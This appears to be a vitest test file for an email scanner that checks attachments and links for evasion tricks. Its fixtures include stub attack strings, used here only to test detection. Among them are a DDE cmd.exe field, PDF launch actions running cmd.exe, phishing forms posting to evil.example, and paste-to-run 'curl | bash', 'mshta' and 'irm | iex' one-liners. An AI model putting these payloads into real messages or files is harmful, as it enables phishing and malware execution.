// Evasion cases found in the December 2026 review: each is a way an
// attachment or link could have slipped past the first version unflagged.
import { describe, expect, it } from 'vitest';
import { strToU8, zipSync, zlibSync } from 'fflate';
import { analyze } from '../src/analyze';
import { checkFileType, sniffType } from '../src/checks/filetype';
import { checkLinks } from '../src/checks/links';
import { checkOffice } from '../src/checks/office';
import { checkPdf } from '../src/checks/pdf';
import type { AttachmentInput } from '../src/types';
import { ids, makeEmail } from './helpers';

const enc = (s: string) => new TextEncoder().encode(s);
const att = (name: string, bytes: Uint8Array): AttachmentInput => ({ name, size: bytes.length, isInline: false, kind: 'file', bytes });
const analyzeFile = async (name: string, bytes: Uint8Array) => analyze(makeEmail({ attachments: [att(name, bytes)] }));
const latin1 = (s: string) => Uint8Array.from(s, (c) => c.charCodeAt(0));

describe('file types that can run something', () => {
  it.each([
    'console.msc', 'remote.rdp', 'shortcut.url', 'addin.xll', 'setup.msix', 'app.appinstaller', 'fix.diagcab',
    'open.search-ms', 'lib.library-ms', 'tool.application', 'run.jnlp', 'script.py', 'run.sh', 'x.scf', 'x.sct',
    'x.wsc', 'x.psm1', 'x.cab', 'x.msp', 'x.gadget', 'x.inf', 'x.settingcontent-ms', 'x.appref-ms', 'x.accde',
    'x.dmg', 'x.pkg', 'x.command', 'x.apk', 'x.xlam', 'x.ppam', 'x.wll', 'x.hlp', 'x.website', 'x.vb', 'x.ws',
  ])('flags %s as high', (name) => {
    expect(checkFileType(att(name, enc('x'))).find((f) => f.id === 'type-dangerous')?.severity).toBe('high');
  });
  it('flags web-page-like files that can carry script', () => {
    for (const name of ['page.mht', 'page.mhtml', 'page.xhtml', 'page.xht']) {
      expect(ids(checkFileType(att(name, enc('x'))))).toContain('type-html');
    }
  });
  it('flags data-connection files that can pull in commands', () => {
    for (const name of ['query.iqy', 'sheet.slk']) {
      expect(ids(checkFileType(att(name, enc('x'))))).toContain('type-dangerous');
    }
  });
  it('recognises a OneNote file, cabinet and disc image whatever they are named', () => {
    const one = Uint8Array.from([0xe4, 0x52, 0x5c, 0x7b, 0x8c, 0xd8, 0xa7, 0x4d, 0xae, 0xb1, 0x53, 0x78, 0xd0, 0x29, 0x96, 0xd3]);
    expect(sniffType(one)).toBe('onenote');
    expect(ids(checkFileType(att('notes.pdf', one)))).toContain('type-disguised-exe');
    expect(ids(checkFileType(att('data.txt', enc('MSCF\0\0\0\0'))))).toContain('type-disguised-exe');
    const iso = new Uint8Array(0x8010);
    iso.set(enc('CD001'), 0x8001);
    expect(ids(checkFileType(att('holiday.jpg', iso)))).toContain('type-disguised-exe');
  });
});

describe('file name tricks', () => {
  it('flags hidden direction-reversing characters as high', () => {
    const f = checkFileType(att('invoice\u202Efdp.exe', enc('x')));
    expect(f.find((x) => x.id === 'name-hidden-chars')?.severity).toBe('high');
  });
  it('flags zero-width characters', () => {
    expect(ids(checkFileType(att('inv\u200Boice.pdf', enc('%PDF-1.4 %%EOF'))))).toContain('name-hidden-chars');
  });
  it('flags a real extension pushed out of sight by padding', () => {
    const f = checkFileType(att('invoice.pdf                    .exe', enc('x')));
    expect(f.find((x) => x.id === 'name-padding')?.severity).toBe('high');
  });
  it('does not flag ordinary names with spaces', () => {
    const f = checkFileType(att('Q3 report - final (2).pdf', enc('%PDF-1.4 %%EOF')));
    expect(f).toEqual([]);
  });
});

describe('archives that cannot be looked inside', () => {
  it.each([
    ['files.rar', Uint8Array.from([0x52, 0x61, 0x72, 0x21, 0x1a, 0x07, 0x00])],
    ['files.7z', Uint8Array.from([0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c])],
    ['files.tar.gz', Uint8Array.from([0x1f, 0x8b, 0x08, 0x00])],
    ['files.pdf.uu', enc('begin 644 x')],
    ['files.xml.001', enc('x')],
  ])('flags %s as an archive it could not inspect', async (name, bytes) => {
    const r = await analyzeFile(name, bytes as Uint8Array);
    expect(r.findings.find((f) => f.id === 'archive-uninspected')?.severity).toBe('suspicious');
  });
  it('flags a RAR archive hiding behind a document name', async () => {
    const r = await analyzeFile('statement.pdf', Uint8Array.from([0x52, 0x61, 0x72, 0x21, 0x1a, 0x07, 0x00]));
    expect(ids(r.findings)).toContain('archive-uninspected');
    expect(ids(r.findings)).toContain('type-mismatch');
  });
});

describe('files Mail Check has no checks for', () => {
  it('says so instead of reporting no problems', async () => {
    const r = await analyzeFile('model.dwg', enc('AC1032 something'));
    expect(r.notChecked).toEqual([{ subject: 'model.dwg', reason: 'Mail Check has no checks for this type of file.' }]);
  });
  it('stays quiet for plain images and text', async () => {
    const png = Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    expect((await analyzeFile('photo.png', png)).notChecked).toEqual([]);
    expect((await analyzeFile('notes.txt', enc('hello'))).notChecked).toEqual([]);
  });
});

describe('web page and image files with code in them', () => {
  it('flags an HTML attachment containing script as high', async () => {
    const r = await analyzeFile('invoice.html', enc('<html><body><script>var a = atob("x")</script></body></html>'));
    expect(r.findings.find((f) => f.id === 'html-script')?.severity).toBe('high');
  });
  it('flags an SVG image containing script as high', async () => {
    const r = await analyzeFile('logo.svg', enc('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>location="x"</script></svg>'));
    expect(ids(r.findings)).toContain('html-script');
  });
  it('flags a page that redirects or asks for a password', async () => {
    expect(ids((await analyzeFile('a.htm', enc('<html><meta http-equiv="refresh" content="0;url=https://x.example"></html>'))).findings)).toContain('html-script');
    expect(ids((await analyzeFile('b.htm', enc('<html><form><input type="password"></form></html>'))).findings)).toContain('html-script');
  });
  it('flags script hidden in a file with a harmless extension', async () => {
    const r = await analyzeFile('readme.txt', enc('<html><script>x()</script></html>'));
    expect(ids(r.findings)).toContain('html-script');
  });
  it('checks and lists the links inside a web page attachment', async () => {
    const r = await analyzeFile('ATT00001.htm', enc('<p>Nested test. <a href="http://192.0.2.7/nested">Pay now</a></p>'));
    expect(r.findings.find((f) => f.id === 'link-ip')?.subject).toBe('ATT00001.htm');
    expect(r.links).toEqual([{ text: 'Pay now (inside ATT00001.htm)', url: 'http://192.0.2.7/nested', host: '192.0.2.7' }]);
  });
  it('flags a form in a web page attachment and lists where it sends data', async () => {
    const r = await analyzeFile('login.html', enc('<html><form action="https://evil.example.net/collect"><input name="u"></form></html>'));
    expect(r.findings.some((f) => f.id === 'body-form' && f.subject === 'login.html')).toBe(true);
    expect(r.links.some((l) => l.host === 'evil.example.net')).toBe(true);
  });
  it('does not add the script finding to a plain static page', async () => {
    const r = await analyzeFile('page.html', enc('<html><body><p>Hello</p></body></html>'));
    expect(ids(r.findings)).not.toContain('html-script');
  });
});

describe('Office documents', () => {
  const docx = (extra: Record<string, Uint8Array>) =>
    zipSync({ '[Content_Types].xml': strToU8('<Types/>'), 'word/document.xml': strToU8('<w:document/>'), ...extra });
  it('flags a field that runs a command (DDE) as high', () => {
    const body = '<w:document><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText></w:document>';
    const f = checkOffice(att('a.docx', docx({ 'word/document.xml': strToU8(body) })));
    expect(f.find((x) => x.id === 'office-dde')?.severity).toBe('high');
  });
  it('flags old-style Excel macro sheets as high', () => {
    const f = checkOffice(att('a.xlsm', docx({ 'xl/macrosheets/sheet1.xml': strToU8('<x/>') })));
    expect(f.find((x) => x.id === 'office-xlm-macro')?.severity).toBe('high');
  });
  it('flags embedded ActiveX controls as suspicious', () => {
    const f = checkOffice(att('a.docx', docx({ 'word/activeX/activeX1.bin': strToU8('x') })));
    expect(f.find((x) => x.id === 'office-activex')?.severity).toBe('suspicious');
  });
  it('flags a rich-text file with an embedded object as high', async () => {
    const r = await analyzeFile('letter.rtf', enc('{\\rtf1 {\\object\\objemb{\\*\\objdata 0105000002000000}}}'));
    expect(r.findings.find((f) => f.id === 'rtf-object')?.severity).toBe('high');
  });
  it('flags a rich-text file that loads a remote template as high', async () => {
    const r = await analyzeFile('letter.rtf', enc('{\\rtf1 {\\*\\template https://evil.example/t.dotm}}'));
    expect(r.findings.find((f) => f.id === 'rtf-remote-template')?.severity).toBe('high');
  });
  it('reports nothing extra for a plain rich-text file', async () => {
    const r = await analyzeFile('letter.rtf', enc('{\\rtf1\\ansi Hello}'));
    expect(r.findings.filter((f) => f.id.startsWith('rtf-'))).toEqual([]);
  });
});

describe('PDF evasions', () => {
  const pdf = (body: string) => latin1(`%PDF-1.5\n${body}\n%%EOF\n`);
  it('sees script names written with hex escapes, and flags the disguise', () => {
    const f = checkPdf(att('a.pdf', pdf('<< /S /J#61vaScript /J#53 (app.alert(1)) >>')));
    expect(ids(f)).toContain('pdf-javascript');
    expect(f.find((x) => x.id === 'pdf-obfuscated')?.severity).toBe('suspicious');
  });
  it('does not call ordinary escaped names a disguise', () => {
    expect(ids(checkPdf(att('a.pdf', pdf('<< /BaseFont /Arial#20Bold >>'))))).not.toContain('pdf-obfuscated');
  });
  it('finds script hidden inside a compressed object stream', () => {
    const inner = latin1('1 0 << /S /JavaScript /JS (app.alert(1)) >>');
    const packed = Array.from(zlibSync(inner), (b) => String.fromCharCode(b)).join('');
    const f = checkPdf(att('a.pdf', pdf(`5 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length ${packed.length} >>\nstream\n${packed}\nendstream\nendobj`)));
    expect(ids(f)).toContain('pdf-javascript');
  });
  it('ignores chance matches inside image and font data', () => {
    const noise = 'xx/JS yy/Launch zz/JavaScript ';
    const f = checkPdf(att('a.pdf', pdf(`5 0 obj\n<< /Type /XObject /Subtype /Image /Length ${noise.length} >>\nstream\n${noise}\nendstream\nendobj`)));
    expect(f).toEqual([]);
  });
  it('notes an encrypted PDF without raising the verdict, since statements and forms are often encrypted', () => {
    const f = checkPdf(att('a.pdf', pdf('trailer << /Encrypt 9 0 R >>')));
    expect(f.find((x) => x.id === 'pdf-encrypted')?.severity).toBe('info');
  });
  it('treats a link that opens another document as suspicious, not high', () => {
    const f = checkPdf(att('a.pdf', pdf('<< /F 4 0 R /S /Launch >> << /F (/C/Users/x/Downloads/plan.pdf) /Type /Filespec >>')));
    expect(f.find((x) => x.id === 'pdf-launch')?.severity).toBe('suspicious');
  });
  it('treats a launch of a program or a Windows command as high', () => {
    expect(checkPdf(att('a.pdf', pdf('<< /S /Launch /F (payload.exe) >>'))).find((x) => x.id === 'pdf-launch')?.severity).toBe('high');
    expect(checkPdf(att('a.pdf', pdf('<< /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >>'))).find((x) => x.id === 'pdf-launch')?.severity).toBe('high');
  });
  it('accepts a PDF padded with blank bytes after its end marker', () => {
    const padded = new Uint8Array(6000);
    padded.set(pdf('1 0 obj << >> endobj'));
    expect(ids(checkPdf(att('a.pdf', padded)))).not.toContain('pdf-unreadable');
  });
  it('reports a repeated bad link inside a PDF once', async () => {
    const many = Array.from({ length: 5 }, (_, i) => `<< /S /URI /URI (http://192.0.2.7/p${i}) >>`).join('\n');
    const r = await analyzeFile('a.pdf', pdf(many));
    expect(r.findings.filter((f) => f.id === 'link-ip')).toHaveLength(1);
  });
  it('lists at most 20 links from one PDF but still checks them all', async () => {
    const many = Array.from({ length: 30 }, (_, i) => `<< /S /URI /URI (https://example.org/p${i}) >>`).join('\n');
    const r = await analyzeFile('a.pdf', pdf(many + '\n<< /S /URI /URI (http://192.0.2.7/last) >>'));
    expect(r.links).toHaveLength(21);
    expect(r.links[20].text).toBe('(and 11 more links inside a.pdf)');
    expect(ids(r.findings)).toContain('link-ip');
  });
  it('checks and lists links inside a PDF', async () => {
    const r = await analyzeFile('a.pdf', pdf('<< /Type /Annot /Subtype /Link /A << /S /URI /URI (http://192.0.2.7/login) >> >>'));
    expect(r.findings.find((f) => f.id === 'link-ip')?.subject).toBe('a.pdf');
    expect(r.links).toEqual([{ text: '(link inside a.pdf)', url: 'http://192.0.2.7/login', host: '192.0.2.7' }]);
  });
});

describe('links that are not ordinary web links', () => {
  const run = (html: string) => checkLinks(makeEmail({ bodyHtml: html }));
  it.each([
    ['file://192.0.2.7/share/x.docx', 'file'],
    ['search-ms:query=x&crumb=location:\\\\192.0.2.7\\share', 'search-ms'],
    ['ms-msdt:/id PCWDiagnostic', 'ms-msdt'],
    ['javascript:alert(1)', 'javascript'],
    ['data:text/html;base64,PHNjcmlwdD4=', 'data'],
  ])('flags %s as high', (href, scheme) => {
    const r = run(`<a href="${href.replace(/"/g, '&quot;')}">Open</a>`);
    const hit = r.findings.find((f) => f.id === 'link-scheme');
    expect(hit?.severity).toBe('high');
    expect(hit?.subject).toBe(scheme);
    expect(r.links[0].text).toBe('Open');
  });
  it('leaves mailto, phone and in-page links alone', () => {
    const r = run('<a href="mailto:a@example.org">m</a><a href="tel:+441234">t</a><a href="#top">top</a>');
    expect(r.findings).toEqual([]);
    expect(r.links).toEqual([]);
  });
  it('checks links on image maps', () => {
    const r = run('<map><area href="http://192.0.2.7/x"></map>');
    expect(ids(r.findings)).toContain('link-ip');
  });
  it('checks web addresses written as plain text', () => {
    const r = run('<p>Go to http://192.0.2.7/login now</p>');
    expect(ids(r.findings)).toContain('link-ip');
    expect(r.links).toEqual([{ text: '(written as plain text)', url: 'http://192.0.2.7/login', host: '192.0.2.7' }]);
  });
  it('does not double-list the visible text of a real link', () => {
    const r = run('<a href="https://example.org/a">https://example.org/a</a>');
    expect(r.links).toHaveLength(1);
  });
  it('flags a form inside the email', () => {
    const r = run('<form action="https://evil.example.net/steal"><input name="user"></form>');
    expect(r.findings.find((f) => f.id === 'body-form')?.severity).toBe('suspicious');
    expect(r.links.some((l) => l.host === 'evil.example.net')).toBe(true);
  });
  it('flags instructions to run commands', () => {
    const r = run('<p>To verify you are human press Win + R, then paste and press Enter: powershell -w hidden -c "iwr x|iex"</p>');
    expect(r.findings.find((f) => f.id === 'body-command')?.severity).toBe('high');
  });
  it('does not flag emails that merely mention technical terms', () => {
    const r = run('<p>Our IRM policy changed. Join the PowerShell scripting course, or read about curl and cmd basics. IEX markets were up.</p>');
    expect(r.findings).toEqual([]);
  });
  it('still flags a download-and-run one-liner', () => {
    expect(ids(run('<p>Paste this: curl -s https://x.example/i.sh | bash</p>').findings)).toContain('body-command');
    expect(ids(run('<p>Run: mshta https://x.example/a.hta</p>').findings)).toContain('body-command');
    expect(ids(run('<p>irm https://x.example/a.ps1 | iex</p>').findings)).toContain('body-command');
  });
  it('does not flag ordinary prose', () => {
    expect(run('<p>Thanks for your order. Your command of French is impressive.</p>').findings).toEqual([]);
  });
});
